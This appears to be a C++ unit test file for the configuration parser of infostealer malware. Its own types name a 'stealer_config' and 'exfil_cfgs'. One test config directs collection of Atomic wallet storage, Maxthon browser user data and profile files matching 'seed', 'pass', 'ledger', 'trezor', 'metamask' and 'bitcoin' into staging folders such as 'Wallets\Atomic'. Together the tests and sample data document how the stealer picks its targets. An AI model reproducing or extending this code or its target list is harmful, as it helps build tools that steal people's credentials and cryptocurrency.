/*
 * This file provides unit tests for parsing configuration JSONs
 */

#include "config.hpp"
#include "util.hpp"
#include <string>
#include <gtest/gtest.h>

TEST(ConfigTests, TestProcessStrVal) {
    wchar_t buf[65];
    pi_memset(buf, 0, sizeof(buf));
    EXPECT_EQ(_processStrVal("\"test\"", 0, buf, 64), 6);
    EXPECT_STREQ(buf, L"test");

    pi_memset(buf, 0, sizeof(buf));
    EXPECT_EQ(_processStrVal("  \"with \\\\ backslash and escapes\\\"\"  ", 0, buf, 64), 35);
    EXPECT_STREQ(buf, L"with \\ backslash and escapes\"");

    EXPECT_EQ(_processStrVal("test\"", 0, buf, 64), -1);
    EXPECT_EQ(_processStrVal("\"test", 0, buf, 64), -1);
}

TEST(ConfigTests, TestProcessIntVal) {
    DWORD buf;
    EXPECT_EQ(_processIntVal("512,", 0, &buf), 3);
    EXPECT_EQ(buf, 512);
    EXPECT_EQ(_processIntVal("512,", 2, &buf), 3);
    EXPECT_EQ(buf, 2);

    EXPECT_EQ(_processIntVal("50102,", 0, &buf), 5);
    EXPECT_EQ(buf, 50102);
    EXPECT_EQ(_processIntVal("50012,", 0, &buf), 5);
    EXPECT_EQ(buf, 50012);

    EXPECT_EQ(_processIntVal(" 0093157281,", 0, &buf), 11);
    EXPECT_EQ(buf, 93157281);
    EXPECT_EQ(_processIntVal(" 0093157281}", 4, &buf), 11);
    EXPECT_EQ(buf, 3157281);

    EXPECT_EQ(_processIntVal("  3647519 ", 0, &buf), 9);
    EXPECT_EQ(buf, 3647519);

    EXPECT_EQ(_processIntVal(",", 0, &buf), -1);
    EXPECT_EQ(_processIntVal("12t,", 0, &buf), -1);
}

TEST(ConfigTests, TestParseConfig) {
    stealer_config cfg;
    EXPECT_EQ(ParseConfig("a", &cfg), FAIL_MALFORMED_CONFIG);
    EXPECT_EQ(ParseConfig(" b", &cfg), FAIL_MALFORMED_CONFIG);
    EXPECT_EQ(ParseConfig(" a ", &cfg), FAIL_MALFORMED_CONFIG);
    EXPECT_EQ(ParseConfig("{", &cfg), FAIL_MALFORMED_CONFIG);
    EXPECT_EQ(ParseConfig("{  \n", &cfg), FAIL_MALFORMED_CONFIG);
    EXPECT_EQ(ParseConfig(" {", &cfg), FAIL_MALFORMED_CONFIG);
    EXPECT_EQ(ParseConfig("}  ", &cfg), FAIL_MALFORMED_CONFIG);
    EXPECT_EQ(ParseConfig("{}", &cfg), FAIL_MALFORMED_CONFIG);
    EXPECT_EQ(ParseConfig(" {\"t\":1} ", &cfg), FAIL_MALFORMED_CONFIG);
    EXPECT_EQ(ParseConfig(" {\"v\":\"t\"} ", &cfg), FAIL_MALFORMED_CONFIG);
    EXPECT_EQ(ParseConfig(" {\"v\":12} ", &cfg), FAIL_WRONG_CONFIG_VER);
    EXPECT_EQ(cfg.version, 12);
    EXPECT_EQ(ParseConfig(" {  \"v\":  4} ", &cfg), ERROR_SUCCESS);
    EXPECT_EQ(cfg.version, 4);
    EXPECT_EQ(ParseConfig(" {  \"v\":  4  } ", &cfg), ERROR_SUCCESS);
    EXPECT_EQ(cfg.version, 4);
    EXPECT_EQ(ParseConfig(" {\"v\": 4,} ", &cfg), FAIL_MALFORMED_CONFIG);
    EXPECT_EQ(ParseConfig(" {\"v\": 4,d} ", &cfg), FAIL_MALFORMED_CONFIG);
    EXPECT_EQ(ParseConfig(" {\"v\": 4 d} ", &cfg), FAIL_MALFORMED_CONFIG);
    EXPECT_EQ(ParseConfig(" {\"v\": 4 ", &cfg), FAIL_MALFORMED_CONFIG);
    EXPECT_EQ(ParseConfig(" {\"v\": 4, ", &cfg), FAIL_MALFORMED_CONFIG);

    EXPECT_EQ(ParseConfig(" {  \"v\":  4, \"ex\": []} ", &cfg), ERROR_SUCCESS);
    EXPECT_EQ(cfg.version, 4);

    std::string json_str = R"({
        "v": 4,
        "ex": [
            {
                "t": 0,
                "p": "%appdata%\\atomic\\LocalStorage\\leveldb",
                "m": ["*"],
                "z": "Wallets\\Atomic",
                "d": 2,
                "fs": 20971520
            },
            {
                "t": 1,
                "p": "%localappdata%\\Maxthon\\UserData",
                "z": "Maxthon"
            },
            {
                "t": 0,
                "p": "%userprofile%",
                "m": ["seed", "pass", "ledger", "trezor", "metamask", "bitcoin"],
                "z": "ImportantFiles\\Profile",
                "d": 3,
                "fs": 1048576
            }
        ]
    })";
    EXPECT_EQ(ParseConfig(json_str.c_str(), &cfg), ERROR_SUCCESS);
    EXPECT_EQ(cfg.version, 4);
    EXPECT_EQ(cfg.num_exfil_cfgs, 3);
    EXPECT_EQ(cfg.exfil_cfgs[0].type, 0);
    EXPECT_STREQ(cfg.exfil_cfgs[0].search_path, L"%appdata%\\atomic\\LocalStorage\\leveldb");
    EXPECT_EQ(cfg.exfil_cfgs[0].num_search_terms, 1);
    EXPECT_STREQ(cfg.exfil_cfgs[0].search_terms[0], L"*");
    EXPECT_STREQ(cfg.exfil_cfgs[0].dest_path, L"Wallets\\Atomic");
    EXPECT_EQ(cfg.exfil_cfgs[0].depth, 2);
    EXPECT_EQ(cfg.exfil_cfgs[0].max_file_size, 20971520);
    
    EXPECT_EQ(cfg.exfil_cfgs[1].type, 1);
    EXPECT_STREQ(cfg.exfil_cfgs[1].search_path, L"%localappdata%\\Maxthon\\UserData");
    EXPECT_STREQ(cfg.exfil_cfgs[1].dest_path, L"Maxthon");
    EXPECT_EQ(cfg.exfil_cfgs[1].depth, 0);
    EXPECT_EQ(cfg.exfil_cfgs[1].max_file_size, 0);

    EXPECT_EQ(cfg.exfil_cfgs[2].type, 0);
    EXPECT_STREQ(cfg.exfil_cfgs[2].search_path, L"%userprofile%");
    EXPECT_EQ(cfg.exfil_cfgs[2].num_search_terms, 6);
    EXPECT_STREQ(cfg.exfil_cfgs[2].search_terms[0], L"seed");
    EXPECT_STREQ(cfg.exfil_cfgs[2].search_terms[1], L"pass");
    EXPECT_STREQ(cfg.exfil_cfgs[2].search_terms[5], L"bitcoin");
    EXPECT_STREQ(cfg.exfil_cfgs[2].dest_path, L"ImportantFiles\\Profile");
    EXPECT_EQ(cfg.exfil_cfgs[2].depth, 3);
    EXPECT_EQ(cfg.exfil_cfgs[2].max_file_size, 1048576);
}